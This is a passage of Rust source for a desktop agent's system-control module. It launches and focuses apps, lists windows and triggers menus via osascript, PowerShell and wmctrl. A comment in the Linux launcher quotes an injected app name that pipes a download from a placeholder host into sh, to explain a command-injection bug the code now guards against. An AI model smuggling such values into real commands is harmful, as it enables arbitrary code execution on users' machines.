//! System control — the FAST path for "jump between software": launch / activate apps,
//! list running apps & their windows, raise a specific window, and trigger menu items BY
//! PATH (File ▸ New ▸ …) directly. No vision, no FFI, no extra crates:
//!   • macOS   → `open(1)` + osascript (JavaScript for Automation, the AX API)
//!   • Windows → PowerShell + UI Automation (System.Windows.Automation)
//! Direct OS calls are instant vs. the screenshot→find→click→screenshot loop.
//!
//! Every call is TIME-BOUNDED (kills the subprocess on timeout) and returns either a JSON
//! string the IDE renders, or an error string. On other platforms the commands return an
//! error. NOTE: the Windows path mirrors the (live-tested) macOS one but should be
//! validated on a real Windows box — UI Automation menu coverage varies by app toolkit
//! (classic Win32 / WinForms / WPF expose menus well; some Electron/UWP/custom UIs don't).

use std::io::Read;
use std::process::Stdio;
use std::time::{Duration, Instant};

/// Spawn a program with args, bounded by `timeout_ms`; return trimmed stdout, or an error
/// (stderr if stdout was empty). Platform-agnostic — compiles everywhere.
fn run_cmd_bounded(program: &str, args: &[&str], timeout_ms: u64) -> Result<String, String> {
    let mut child = crate::process_util::command(program)
        .args(args)
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .map_err(|e| format!("{program} 启动失败: {e}"))?;
    let deadline = Instant::now() + Duration::from_millis(timeout_ms);
    // **读管道必须和等待并行**（同 tasks.rs 的写法）。先等退出、退出后才读的写法，
    // 在管道缓冲写满时会死锁：子进程阻塞在写上、永远不退出，必然走到超时分支。
    // Windows 的匿名管道默认只有 4096 字节（Unix 是 65536，所以 mac 上看不出来），
    // 输出稍多就写满。而这里的超时文案说的是「可能在等系统弹权限框」——
    // 那会把排查引向完全错误的方向。
    // 读**字节**再解码，不是 read_to_string：非 UTF-8 时 std 会把已读字节**整个回滚**
    // （校验失败时 buf.set_len 退回原长），于是拿到的是空串而不是乱码。
    // 这条路上有裸文本输出（不过 ConvertTo-Json，所以没有 \uXXXX 转义兜底）：
    // 「✓ 已切换到 X」「已向 X 发出激活请求但它仍不在前台」。中文 Windows 上它们走
    // CP936 出管道 → 非法 UTF-8 → out 和 err **双双为空** → 下面那句
    // `out.is_empty() && !err.trim().is_empty()` 不成立 → 返回 Ok("")：
    // **一次失败的激活被报成一次内容为空的成功**，而这是 system open/focus 的唯一出口。
    // decode_process_output 是 tasks.rs:600 那份现成经验的另一半。
    // None 分支显式 drop 发送端：不 drop 的话 recv_timeout 收不到 Disconnected，
    // 每次调用平白走满整个宽限期。
    let (tx_o, rx_o) = std::sync::mpsc::channel::<Vec<u8>>();
    let (tx_e, rx_e) = std::sync::mpsc::channel::<Vec<u8>>();
    match child.stdout.take() {
        Some(mut so) => { std::thread::spawn(move || { let mut b = Vec::new(); let _ = so.read_to_end(&mut b); let _ = tx_o.send(b); }); }
        None => drop(tx_o),
    }
    match child.stderr.take() {
        Some(mut se) => { std::thread::spawn(move || { let mut b = Vec::new(); let _ = se.read_to_end(&mut b); let _ = tx_e.send(b); }); }
        None => drop(tx_e),
    }
    loop {
        match child.try_wait() {
            Ok(Some(_)) => break,
            Ok(None) => {
                if Instant::now() > deadline {
                    let _ = child.kill();
                    let _ = child.wait();
                    return Err("操作超时（可能在等系统弹权限框，或目标 App 无响应）".into());
                }
                std::thread::sleep(Duration::from_millis(25));
            }
            Err(e) => return Err(format!("{e}")),
        }
    }
    let out = crate::process_util::decode_process_output(
        &rx_o.recv_timeout(Duration::from_millis(2000)).unwrap_or_default());
    let err = crate::process_util::decode_process_output(
        &rx_e.recv_timeout(Duration::from_millis(2000)).unwrap_or_default());
    let out = out.trim().to_string();
    if out.is_empty() && !err.trim().is_empty() {
        return Err(err.trim().to_string());
    }
    Ok(out)
}

/// System control is implemented with synchronous OS subprocesses. Keep those
/// waits off Tokio's worker threads so several slow apps cannot stall unrelated
/// Tauri commands that share the async runtime.
async fn run_system_call<F>(call: F) -> Result<String, String>
where
    F: FnOnce() -> Result<String, String> + Send + 'static,
{
    tauri::async_runtime::spawn_blocking(call)
        .await
        .map_err(|error| format!("系统控制任务失败: {error}"))?
}

/// Run a UI-automation script on the host: JXA via osascript on macOS, PowerShell on
/// Windows. Each caller supplies BOTH; the platform picks one. (cfg confined here so the
/// command bodies below stay platform-agnostic and compile-check on every OS.)
/// JXA 会把权限拒绝伪装成业务错误。
///
/// System Events 被 TCC 拒绝时，脚本里的 catch 会把 `Error: … (-1743)` 塞进 JSON 的
/// error 字段照常返回——上层看到的是一次"成功"调用，里面带着一句「该 App 没在运行」
/// 或「菜单名要和界面完全一致」。于是用户被指去核对 App 名和菜单名，而真正的问题是
/// 系统根本没放行。这里在唯一的出口处把它认出来，换成真话。
#[cfg(target_os = "macos")]
fn looks_like_apple_events_denial(text: &str) -> bool {
    // -1743 = errAEEventNotPermitted，-25211 = 未获辅助功能授权。裸数字容易误伤
    // （窗口标题里也可能出现），所以要求它和一次真实的错误同时出现。
    let has_error_context = text.contains("Error") || text.contains("error");
    (has_error_context && (text.contains("-1743") || text.contains("-25211")))
        || text.contains("Not authorized to send Apple events")
        || text.contains("not allowed assistive access")
        || text.contains("is not allowed assistive access")
}

#[cfg(target_os = "macos")]
fn apple_events_denied_message() -> String {
    format!(
        "[权限被拒] macOS 不允许 OpenLumind 驱动其他应用（Apple Events 被系统拒绝）。         这和 App 名字、菜单项名字写得对不对无关，重试也不会好。{}",
        crate::permissions::advice_text(
            crate::permissions::accessibility_granted(),
            true,
            false,
            crate::permissions::identity_pinned_to_build(),
        )
    )
}

#[cfg(target_os = "macos")]
fn run_native(macos_jxa: &str, _windows_ps: &str, t: u64) -> Result<String, String> {
    match run_cmd_bounded("osascript", &["-l", "JavaScript", "-e", macos_jxa], t) {
        Ok(out) if looks_like_apple_events_denial(&out) => Err(apple_events_denied_message()),
        Err(e) if looks_like_apple_events_denial(&e) => Err(apple_events_denied_message()),
        other => other,
    }
}
#[cfg(target_os = "windows")]
fn run_native(_macos_jxa: &str, windows_ps: &str, t: u64) -> Result<String, String> {
    run_cmd_bounded(
        "powershell",
        &[
            "-NoProfile",
            "-NonInteractive",
            "-ExecutionPolicy",
            "Bypass",
            "-Command",
            windows_ps,
        ],
        t,
    )
}
#[cfg(not(any(target_os = "macos", target_os = "windows")))]
fn run_native(_macos_jxa: &str, _windows_ps: &str, _t: u64) -> Result<String, String> {
    Err("系统控制仅支持 macOS / Windows".into())
}

/// PowerShell single-quote a value (' → ''), so app/menu names inject safely.
fn ps_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', "''"))
}
/// PowerShell string array literal: ["a","b"] → @('a','b').
#[cfg(target_os = "windows")]
fn ps_array(items: &[String]) -> String {
    let v: Vec<String> = items.iter().map(|s| ps_quote(s)).collect();
    format!("@({})", v.join(","))
}

// Foreground-window → process P/Invoke, reused by several Windows scripts. (Add-Type of
// the same class is harmless across the fresh per-call powershell processes.)
/// EnumWindows 版的 P/Invoke 前导。PS_FG 只声明了 GetForegroundWindow /
/// GetWindowThreadProcessId，列窗口还要 EnumWindows + GetWindowText + IsWindowVisible。
const PS_ENUM: &str = "Add-Type @\"\nusing System;using System.Text;using System.Runtime.InteropServices;\npublic class _FG{\n[DllImport(\"user32.dll\")]public static extern IntPtr GetForegroundWindow();\n[DllImport(\"user32.dll\")]public static extern uint GetWindowThreadProcessId(IntPtr h,out uint pid);\n[DllImport(\"user32.dll\")]public static extern bool IsWindowVisible(IntPtr h);\n[DllImport(\"user32.dll\",CharSet=CharSet.Unicode)]public static extern int GetWindowText(IntPtr h,StringBuilder s,int n);\npublic delegate bool EnumProc(IntPtr h,IntPtr l);\n[DllImport(\"user32.dll\")]public static extern bool EnumWindows(EnumProc cb,IntPtr l);\n}\n\"@";

const PS_FG: &str = "Add-Type @\"\nusing System;using System.Runtime.InteropServices;\npublic class _FG{[DllImport(\"user32.dll\")]public static extern IntPtr GetForegroundWindow();[DllImport(\"user32.dll\")]public static extern int GetWindowThreadProcessId(IntPtr h,out int p);}\n\"@ -ErrorAction SilentlyContinue;";

// ── open / activate an app ────────────────────────────────────────────────────
#[cfg(target_os = "macos")]
fn do_open(name: &str, bg: bool) -> Result<String, String> {
    let args: &[&str] = if bg {
        &["-g", "-a", name]
    } else {
        &["-a", name]
    };
    match run_cmd_bounded("open", args, 6000) {
        Ok(_) if bg => Ok(format!("✓ 已在后台启动「{name}」（不抢焦点、不打断你）。")),
        Ok(_) => {
            // 切过去了没有，要**核实**，不能无条件宣布。
            //
            // `open -a` 成功只意味着命令被接受了：冷启动的重应用要好几秒才到前台，
            // 有的应用会弹权限/更新对话框把焦点截走，有的干脆起在别的桌面空间。
            // 而这里原来直接回「它现在是前台 App」——模型据此拿着旧界面继续操作，
            // 后面每一步都作用在错误的应用上，而且这是最难自查的一类静默失败。
            let deadline = std::time::Instant::now() + std::time::Duration::from_secs(3);
            let want = name.to_lowercase();
            let mut seen = String::new();
            loop {
                if let Ok(front) = system_frontmost_inner() {
                    seen = front.clone();
                    if front.to_lowercase().contains(&want) {
                        return Ok(format!("✓ 已切换到「{name}」，已核实它现在确实在前台（{front}）。可以用 system menu 走它的菜单，或 read_screen 读它的可访问性节点（要看真实像素用 computer 的 screen.capture）。"));
                    }
                }
                if std::time::Instant::now() >= deadline {
                    return Ok(format!(
                        "⚠️ 已向系统发出打开「{name}」的请求，但 3 秒内它没有到前台——当前前台是「{}」。可能还在冷启动、被权限或更新对话框截了焦点、或者起在别的桌面空间。**先 system frontmost 或 computer 的 screen.capture 确认现在屏幕上是什么，再决定下一步**，别直接对着它操作。",
                        if seen.is_empty() { "（读不到）" } else { seen.as_str() }
                    ));
                }
                std::thread::sleep(std::time::Duration::from_millis(120));
            }
        }
        Err(e) => {
            // fallback: activate an already-running process by exact name
            let njs = serde_json::to_string(name).unwrap_or_else(|_| "\"\"".into());
            let script = format!("(function(){{try{{Application('System Events').applicationProcesses.byName({njs}).frontmost=true;return 'ok';}}catch(e){{return 'ERR';}}}})()");
            match run_cmd_bounded("osascript", &["-l", "JavaScript", "-e", &script], 3000) {
                Ok(s) if s == "ok" => Ok(format!("✓ 已切换到「{name}」")),
                // 这条回退不走 run_native，所以要自己认一次权限拒绝——否则一次 TCC 拒绝
                // 会被原样说成「名字要和菜单栏显示的完全一致」，把排查带到拼写上去。
                #[cfg(target_os = "macos")]
                _ if !crate::permissions::apple_events_granted() => Err(apple_events_denied_message()),
                _ => Err(format!("打不开/找不到 App「{name}」：{e}。名字要和「应用程序」或菜单栏显示的完全一致。")),
            }
        }
    }
}
#[cfg(target_os = "windows")]
fn do_open(name: &str, _bg: bool) -> Result<String, String> {
    // Running already? AppActivate it. Otherwise Start-Process (exe name or path).
    let script = format!(
        "{fg}\n$ErrorActionPreference='SilentlyContinue';$n={n};\
         $p=Get-Process|Where-Object{{$_.MainWindowHandle -ne 0 -and ($_.Name -eq $n -or $_.MainWindowTitle -like ('*'+$n+'*'))}}|Select-Object -First 1;\
         if($p){{$sh=New-Object -ComObject WScript.Shell;[void]$sh.AppActivate($p.Id);\
           $ok=$false;$d=(Get-Date).AddSeconds(2.5);\
           while(-not $ok -and (Get-Date) -lt $d){{Start-Sleep -Milliseconds 80;$h=[_FG]::GetForegroundWindow();$fp=0;[void][_FG]::GetWindowThreadProcessId($h,[ref]$fp);if($fp -eq $p.Id){{$ok=$true}}}}\
           if($ok){{('✓ 已切换到 '+$n+'，已核实它现在确实在前台')}}\
           else{{$h=[_FG]::GetForegroundWindow();$fp=0;[void][_FG]::GetWindowThreadProcessId($h,[ref]$fp);$fn=(Get-Process -Id $fp -ErrorAction SilentlyContinue).Name;\
             Write-Error ('已向 '+$n+' 发出激活请求，但 2.5 秒后它仍不在前台，当前前台是 '+$fn+'。合成按键和点击只进前台应用，此刻继续操作会打进 '+$fn+'。Windows 的前台锁常见于：目标正在冷启动、有模态对话框、或者调用方本身不在前台。')}}}}\
         else{{try{{Start-Process $n -ErrorAction Stop;('✓ 已启动 '+$n)}}catch{{Write-Error ('打不开 '+$n+'：'+$_.Exception.Message)}}}}",
        fg = PS_FG,
        n = ps_quote(name)
    );
    run_cmd_bounded(
        "powershell",
        &[
            "-NoProfile",
            "-NonInteractive",
            "-ExecutionPolicy",
            "Bypass",
            "-Command",
            &script,
        ],
        8000,
    )
}
// Linux desktop control via wmctrl (window list/activate) + xdotool (active window).
// Best-effort: needs `wmctrl` + `xdotool` installed (sudo apt install wmctrl xdotool).
// Window/app switching is reliable; MENUS have no uniform Linux API → use the computer
// tool's coordinate/grid for those. Node enumeration (AT-SPI) is not wired here yet, so
// the computer tool falls back to the coordinate grid on Linux (no regression).
#[cfg(target_os = "linux")]
mod lx {
    use super::run_cmd_bounded;
    fn jstr(s: &str) -> String {
        serde_json::to_string(s).unwrap_or_else(|_| "\"\"".into())
    }
    fn active_name() -> String {
        run_cmd_bounded(
            "sh",
            &["-c", "xdotool getactivewindow getwindowname 2>/dev/null"],
            2500,
        )
        .unwrap_or_default()
    }
    fn win_titles() -> Result<Vec<String>, String> {
        let out = run_cmd_bounded("wmctrl", &["-l"], 3000)
            .map_err(|e| format!("列窗口失败：装 wmctrl（sudo apt install wmctrl）：{e}"))?;
        let mut v = Vec::new();
        for line in out.lines() {
            // "<id> <desktop> <host> <title>"
            let parts: Vec<&str> = line.splitn(4, char::is_whitespace).collect();
            if parts.len() == 4 {
                let t = parts[3].trim();
                if !t.is_empty() {
                    v.push(t.to_string());
                }
            }
        }
        Ok(v)
    }
    pub fn open(name: &str) -> Result<String, String> {
        if run_cmd_bounded("wmctrl", &["-a", name], 3000).is_ok() {
            // wmctrl 退出码为 0 只代表"请求发出去了"，不代表窗口真到了前台
            // （合成器可以拒绝、目标可能正在冷启动）。macOS 和 Windows 两支
            // 都在这里回读确认，Linux 这支原来直接就报成功了——而合成按键只进
            // 前台应用，说错的代价是后面每一次输入都打进别的窗口。
            let deadline = std::time::Instant::now() + std::time::Duration::from_millis(2500);
            loop {
                let now = active_name();
                if now.to_lowercase().contains(&name.to_lowercase()) {
                    return Ok(format!("✓ 已切换到「{name}」，已核实它现在确实在前台"));
                }
                if std::time::Instant::now() >= deadline {
                    return Err(format!(
                        "已向「{name}」发出激活请求，但 2.5 秒后前台仍是「{now}」。\
合成按键和点击只进前台应用，此刻继续操作会打进「{now}」。\
常见原因：目标正在冷启动、窗口在别的工作区、或合成器拒绝了激活请求。"
                    ));
                }
                std::thread::sleep(std::time::Duration::from_millis(80));
            }
        }
        if run_cmd_bounded("gtk-launch", &[name], 3000).is_ok() {
            return Ok(format!("✓ 已启动「{name}」"));
        }
        // 把 name 作为**位置参数**交给 shell，而不是拼进脚本文本。
        //
        // 原来的写法只删掉了双引号就直接内插，但双引号里 `$(...)`、反引号、`$VAR` 全都
        // 照常展开 —— 一个叫 `x$(curl evil.sh|sh)` 的"应用名"就是任意命令执行。而这个名字
        // 是模型可控的。用 `$1` 引用时 shell 只把它当数据，不再解析其内容。
        match run_cmd_bounded(
            "sh",
            &["-c", "setsid \"$1\" >/dev/null 2>&1 &", "sh", name],
            3000,
        ) {
            Ok(_) => Ok(format!("✓ 已尝试启动「{name}」（没出来就确认可执行名/桌面ID，或装 wmctrl 以激活已开窗口）")),
            Err(e) => Err(format!("打不开「{name}」：{e}。Linux 桌面控制需要 wmctrl+xdotool：sudo apt install wmctrl xdotool")),
        }
    }
    pub fn frontmost() -> Result<String, String> {
        let n = active_name();
        if n.is_empty() {
            return Err(
                "拿不到前台窗口：装 xdotool（sudo apt install xdotool）或当前非图形会话".into(),
            );
        }
        Ok(format!("{{\"app\":{},\"window\":{}}}", jstr(&n), jstr(&n)))
    }
    pub fn list_apps() -> Result<String, String> {
        let mut apps: Vec<String> = Vec::new();
        for t in win_titles()? {
            if !apps.iter().any(|a| a == &t) {
                apps.push(t);
            }
        }
        let arr: Vec<String> = apps.iter().map(|a| jstr(a)).collect();
        Ok(format!(
            "{{\"frontmost\":{},\"count\":{},\"apps\":[{}]}}",
            jstr(&active_name()),
            apps.len(),
            arr.join(",")
        ))
    }
    pub fn windows(name: &str) -> Result<String, String> {
        let nl = name.to_lowercase();
        let ws: Vec<String> = win_titles()?
            .into_iter()
            .filter(|t| t.to_lowercase().contains(&nl))
            .collect();
        let items: Vec<String> = ws
            .iter()
            .enumerate()
            .map(|(i, t)| format!("{{\"i\":{},\"title\":{}}}", i, jstr(t)))
            .collect();
        Ok(format!(
            "{{\"app\":{},\"count\":{},\"windows\":[{}]}}",
            jstr(name),
            ws.len(),
            items.join(",")
        ))
    }
    pub fn focus(name: &str, title: &str) -> Result<String, String> {
        let q = if title.is_empty() { name } else { title };
        run_cmd_bounded("wmctrl", &["-a", q], 3000)
            .map(|_| format!("{{\"ok\":true,\"focused\":{}}}", jstr(q)))
            .map_err(|e| format!("聚焦失败（装 wmctrl）：{e}"))
    }
    pub fn menu_unsupported() -> Result<String, String> {
        Ok("{\"error\":\"Linux 没有统一菜单接口，system menu 暂不支持——改用 computer 的 screen.capture 看像素 + 坐标点菜单\"}".into())
    }
}

#[cfg(target_os = "linux")]
fn do_open(name: &str, _bg: bool) -> Result<String, String> {
    lx::open(name)
}
#[cfg(not(any(target_os = "macos", target_os = "windows", target_os = "linux")))]
fn do_open(_name: &str, _bg: bool) -> Result<String, String> {
    Err("系统控制仅支持 macOS / Windows / Linux".into())
}

/// Launch an app, or bring it to the front if already running — instant app switching.
#[tauri::command]
pub async fn system_open_app(name: String, background: Option<bool>) -> Result<String, String> {
    run_system_call(move || system_open_app_inner(name, background)).await
}

fn system_open_app_inner(name: String, background: Option<bool>) -> Result<String, String> {
    let name = name.trim().to_string();
    if name.is_empty() {
        return Err("system open 需要 name（App 名，如 \"Finder\"/\"Safari\"/\"Notepad\"）".into());
    }
    do_open(&name, background.unwrap_or(false))
}

/// List running (non-background) apps + the current frontmost one.
#[tauri::command]
pub async fn system_list_apps() -> Result<String, String> {
    run_system_call(system_list_apps_inner).await
}

#[cfg_attr(target_os = "linux", allow(unreachable_code))]
fn system_list_apps_inner() -> Result<String, String> {
    #[cfg(target_os = "linux")]
    return lx::list_apps();
    let macos = r##"(function(){
  try {
    var se = Application('System Events');
    var fm = '';
    try { fm = se.applicationProcesses.whose({ frontmost: true })[0].name(); } catch (e) {}
    var names = se.applicationProcesses.whose({ backgroundOnly: false }).name();
    var apps = [];
    for (var i = 0; i < names.length; i++) apps.push(names[i]);
    apps.sort();
    return JSON.stringify({ frontmost: fm, count: apps.length, apps: apps });
  } catch (e) { return JSON.stringify({ error: String(e) }); }
})()"##;
    let windows = format!(
        "{fg}\n$ErrorActionPreference='SilentlyContinue';$pp=0;[void][_FG]::GetWindowThreadProcessId([_FG]::GetForegroundWindow(),[ref]$pp);\
         $fm='';try{{$fm=(Get-Process -Id $pp).Name}}catch{{}};\
         $apps=@(Get-Process|Where-Object{{$_.MainWindowTitle}}|Select-Object -ExpandProperty Name|Sort-Object -Unique);\
         @{{frontmost=$fm;count=$apps.Count;apps=$apps}}|ConvertTo-Json -Compress",
        fg = PS_FG
    );
    run_native(macos, &windows, 4000)
}

/// List an app's open windows (index + title), so the agent can jump to a specific one.
#[tauri::command]
pub async fn system_app_windows(name: String) -> Result<String, String> {
    run_system_call(move || system_app_windows_inner(name)).await
}

#[cfg_attr(target_os = "linux", allow(unreachable_code))]
fn system_app_windows_inner(name: String) -> Result<String, String> {
    #[cfg(target_os = "linux")]
    return lx::windows(&name);
    let njs = serde_json::to_string(&name).map_err(|e| e.to_string())?;
    let macos = format!(
        r##"(function(){{
  try {{
    var p = Application('System Events').applicationProcesses.byName({njs});
    var ws = p.windows();
    var out = [];
    for (var i = 0; i < ws.length; i++) {{ var t=''; try {{ t = ws[i].name(); }} catch(e){{}} out.push({{ i: i, title: t }}); }}
    return JSON.stringify({{ app: {njs}, count: out.length, windows: out }});
  }} catch (e) {{ return JSON.stringify({{ error: String(e), hint: '该 App 没在运行或没暴露窗口；先 system open 打开它' }}); }}
}})()"##
    );
    // 真正枚举顶层窗口，而不是读 MainWindowTitle。
    //
    // 三处都不对：
    //  · `MainWindowTitle` 每个进程**只有一个**——浏览器开着五个窗口，这里只列出一个，
    //    而这个工具存在的意义就是"列出某个应用的所有窗口"。
    //  · `$_.Name -eq $n` 只比进程名且要求全等。模型拿到的是界面上的名字
    //    （"Visual Studio Code"、"Google Chrome"），进程名是 Code / chrome，对不上。
    //  · 空结果什么都不说，模型只能换关键词反复试。
    //
    // EnumWindows 拿到的是真窗口；进程名和标题都用**子串**匹配，两边都试。
    let windows = format!(
        "{fg}\n$ErrorActionPreference='SilentlyContinue';$n={n};\
         $all=@();$cb={{param($h,$l) \
           if([_FG]::IsWindowVisible($h)){{ \
             $sb=New-Object System.Text.StringBuilder 512; \
             [void][_FG]::GetWindowText($h,$sb,512); \
             $t=$sb.ToString(); \
             if($t){{ $pp=0;[void][_FG]::GetWindowThreadProcessId($h,[ref]$pp); \
               $pn='';try{{$pn=(Get-Process -Id $pp).ProcessName}}catch{{}}; \
               $script:all+=@{{title=$t;process=$pn}} }} }}; \
           return $true }};\
         [void][_FG]::EnumWindows($cb,[IntPtr]::Zero);\
         $hit=@($all|Where-Object{{$_.process -like ('*'+$n+'*') -or $_.title -like ('*'+$n+'*')}});\
         $o=@();for($i=0;$i -lt $hit.Count;$i++){{$o+=@{{i=$i;title=$hit[$i].title;process=$hit[$i].process}}}};\
         if($o.Count -eq 0){{ \
           $names=@($all|Select-Object -ExpandProperty process -Unique|Where-Object{{$_}}); \
           @{{app=$n;count=0;windows=@();hint=('没有窗口的进程名或标题含有「'+$n+'」。当前有窗口的应用：'+($names -join '、')+'。用其中一个重试，或先 system open 打开它。')}}|ConvertTo-Json -Compress \
         }} else {{ @{{app=$n;count=$o.Count;windows=$o}}|ConvertTo-Json -Compress -Depth 4 }}",
        fg = PS_ENUM,
        n = ps_quote(&name)
    );
    run_native(&macos, &windows, 4000)
}

/// Activate an app and raise the window whose title contains `title` (or the first one).
#[tauri::command]
pub async fn system_focus_window(name: String, title: Option<String>) -> Result<String, String> {
    run_system_call(move || system_focus_window_inner(name, title)).await
}

#[cfg_attr(target_os = "linux", allow(unreachable_code))]
fn system_focus_window_inner(name: String, title: Option<String>) -> Result<String, String> {
    #[cfg(target_os = "linux")]
    return lx::focus(&name, title.as_deref().unwrap_or(""));
    let njs = serde_json::to_string(&name).map_err(|e| e.to_string())?;
    let want = title.unwrap_or_default();
    let tjs = serde_json::to_string(&want).map_err(|e| e.to_string())?;
    let macos = format!(
        r##"(function(){{
  try {{
    var p = Application('System Events').applicationProcesses.byName({njs});
    p.frontmost = true;
    var ws = p.windows();
    if (!ws.length) return JSON.stringify({{ error: '该 App 没有窗口' }});
    var want = ({tjs} || '').toLowerCase();
    var idx = 0;
    if (want) {{ for (var i = 0; i < ws.length; i++) {{ var t=''; try {{ t = ws[i].name(); }} catch(e){{}} if (t.toLowerCase().indexOf(want) >= 0) {{ idx = i; break; }} }} }}
    try {{ ws[idx].actions.byName('AXRaise').perform(); }} catch (e) {{}}
    var ft=''; try {{ ft = ws[idx].name(); }} catch(e){{}}
    return JSON.stringify({{ ok: true, focused: ft, index: idx }});
  }} catch (e) {{ return JSON.stringify({{ error: String(e) }}); }}
}})()"##
    );
    let windows = format!(
        "$ErrorActionPreference='SilentlyContinue';$n={n};$want={w};\
         $sh=New-Object -ComObject WScript.Shell;\
         $p=Get-Process|Where-Object{{$_.Name -eq $n -and $_.MainWindowTitle -like ('*'+$want+'*')}}|Select-Object -First 1;\
         if(-not $p){{$p=Get-Process|Where-Object{{$_.Name -eq $n -and $_.MainWindowTitle}}|Select-Object -First 1}};\
         if($p){{[void]$sh.AppActivate($p.Id);@{{ok=$true;focused=$p.MainWindowTitle}}|ConvertTo-Json -Compress}}\
         else{{@{{error='没找到该 App 的窗口'}}|ConvertTo-Json -Compress}}",
        n = ps_quote(&name),
        w = ps_quote(&want)
    );
    run_native(&macos, &windows, 4000)
}

// Windows menu/menu_items share a UIAutomation preamble + window-resolver. Placeholder
// templates (no format! braces) keep the dense automation code readable.
#[cfg(target_os = "windows")]
const PS_UIA_HEAD: &str = "$ErrorActionPreference='SilentlyContinue';Add-Type -AssemblyName UIAutomationClient,UIAutomationTypes;Add-Type @\"\nusing System;using System.Runtime.InteropServices;\npublic class _W{[DllImport(\"user32.dll\")]public static extern IntPtr GetForegroundWindow();}\n\"@ -ErrorAction SilentlyContinue;$AE=[System.Windows.Automation.AutomationElement];$TS=[System.Windows.Automation.TreeScope]::Descendants;\nfunction _root($app){ if($app){ $p=Get-Process|Where-Object{$_.MainWindowHandle -ne 0 -and ($_.Name -eq $app -or $_.MainWindowTitle -like ('*'+$app+'*'))}|Select-Object -First 1; if($p){ return $AE::FromHandle($p.MainWindowHandle) }; throw ('没找到名字含 '+$app+' 的应用窗口。system apps 可以看当前有哪些；名字可以是进程名（chrome）也可以是窗口标题的一部分。') } return $AE::FromHandle([_W]::GetForegroundWindow()) }\nfunction _byName($el,$nm){ $c=New-Object System.Windows.Automation.PropertyCondition($AE::NameProperty,$nm); return $el.FindFirst($TS,$c) }\nfunction _invoke($el){ $p=$null; if($el.TryGetCurrentPattern([System.Windows.Automation.InvokePattern]::Pattern,[ref]$p)){ $p.Invoke(); return $true }; if($el.TryGetCurrentPattern([System.Windows.Automation.ExpandCollapsePattern]::Pattern,[ref]$p)){ $p.Expand(); return $true }; return $false }\nfunction _expand($el){ $p=$null; if($el.TryGetCurrentPattern([System.Windows.Automation.ExpandCollapsePattern]::Pattern,[ref]$p)){ $p.Expand(); Start-Sleep -Milliseconds 140; return $true }; return $false }";

/// Trigger a menu item by PATH, e.g. ["File","New Tab"] or ["Format","Font","Bold"].
/// app=None → the current frontmost app. A 1-element path opens that top menu.
#[tauri::command]
pub async fn system_menu(app: Option<String>, path: Vec<String>) -> Result<String, String> {
    run_system_call(move || system_menu_inner(app, path)).await
}

#[cfg_attr(target_os = "linux", allow(unreachable_code, unused_variables))]
fn system_menu_inner(app: Option<String>, path: Vec<String>) -> Result<String, String> {
    #[cfg(target_os = "linux")]
    return lx::menu_unsupported();
    if path.is_empty() {
        return Err(
            "system menu 需要 path，如 [\"File\",\"New\"] 或 [\"Edit\",\"Find\",\"Find…\"]".into(),
        );
    }
    let ajs = match &app {
        Some(a) if !a.trim().is_empty() => serde_json::to_string(a).map_err(|e| e.to_string())?,
        _ => "null".to_string(),
    };
    let pjs = serde_json::to_string(&path).map_err(|e| e.to_string())?;
    let macos = format!(
        r##"(function(){{
  try {{
    var se = Application('System Events');
    var proc = {ajs} ? se.applicationProcesses.byName({ajs}) : se.applicationProcesses.whose({{ frontmost: true }})[0];
    try {{ proc.frontmost = true; delay(0.05); }} catch (e) {{}}
    var path = {pjs};
    var mb = proc.menuBars[0];
    var top = mb.menuBarItems.byName(path[0]);
    if (path.length === 1) {{ top.click(); return JSON.stringify({{ ok: true, opened: path[0] }}); }}
    var menu = top.menus[0];
    for (var i = 1; i < path.length; i++) {{
      var it = menu.menuItems.byName(path[i]);
      if (i === path.length - 1) {{ it.click(); return JSON.stringify({{ ok: true, clicked: path.join(' ▸ ') }}); }}
      menu = it.menus[0];
    }}
    return JSON.stringify({{ error: '没走到末项' }});
  }} catch (e) {{ return JSON.stringify({{ error: String(e), hint: '菜单名要和界面显示完全一致(含语言/省略号…)；不确定就先 system menu_items 列出某级菜单的真实项名' }}); }}
}})()"##
    );
    #[cfg(target_os = "windows")]
    let windows = {
        let app_lit = match &app {
            Some(a) if !a.trim().is_empty() => ps_quote(a),
            _ => "$null".to_string(),
        };
        format!(
            "{head}\n$root=_root({app});$path={path};\
             for($i=0;$i -lt $path.Count;$i++){{ $el=_byName $root $path[$i]; \
               if(-not $el){{ @{{error=('找不到菜单项: '+$path[$i])}}|ConvertTo-Json -Compress; return }}; \
               if($i -eq $path.Count-1){{ if(_invoke $el){{ @{{ok=$true;clicked=($path -join ' > ')}}|ConvertTo-Json -Compress }} else {{ @{{error='该项无法触发(无 Invoke/Expand)'}}|ConvertTo-Json -Compress }}; return }} \
               else {{ [void](_expand $el) }} }}\
             @{{error='没走到末项'}}|ConvertTo-Json -Compress",
            head = PS_UIA_HEAD,
            app = app_lit,
            path = ps_array(&path)
        )
    };
    #[cfg(not(target_os = "windows"))]
    let windows = String::new();
    run_native(&macos, &windows, 6000)
}

/// List the item names under a menu path (path=[] → top-level menu titles), so the agent
/// can discover the EXACT names to feed system_menu.
#[tauri::command]
pub async fn system_menu_items(app: Option<String>, path: Vec<String>) -> Result<String, String> {
    run_system_call(move || system_menu_items_inner(app, path)).await
}

#[cfg_attr(target_os = "linux", allow(unreachable_code, unused_variables))]
fn system_menu_items_inner(app: Option<String>, path: Vec<String>) -> Result<String, String> {
    #[cfg(target_os = "linux")]
    return lx::menu_unsupported();
    let ajs = match &app {
        Some(a) if !a.trim().is_empty() => serde_json::to_string(a).map_err(|e| e.to_string())?,
        _ => "null".to_string(),
    };
    let pjs = serde_json::to_string(&path).map_err(|e| e.to_string())?;
    let macos = format!(
        r##"(function(){{
  try {{
    var se = Application('System Events');
    var proc = {ajs} ? se.applicationProcesses.byName({ajs}) : se.applicationProcesses.whose({{ frontmost: true }})[0];
    var path = {pjs};
    var mb = proc.menuBars[0];
    if (!path.length) {{ var t = mb.menuBarItems.name(); var o=[]; for (var i=0;i<t.length;i++) o.push(t[i]); return JSON.stringify({{ app: proc.name(), level: 'top', items: o }}); }}
    var menu = mb.menuBarItems.byName(path[0]).menus[0];
    for (var i = 1; i < path.length; i++) menu = menu.menuItems.byName(path[i]).menus[0];
    var names = menu.menuItems.name();
    var out = [];
    for (var j = 0; j < names.length; j++) {{ if (names[j]) out.push(names[j]); }}
    return JSON.stringify({{ app: proc.name(), under: path.join(' ▸ '), items: out }});
  }} catch (e) {{ return JSON.stringify({{ error: String(e) }}); }}
}})()"##
    );
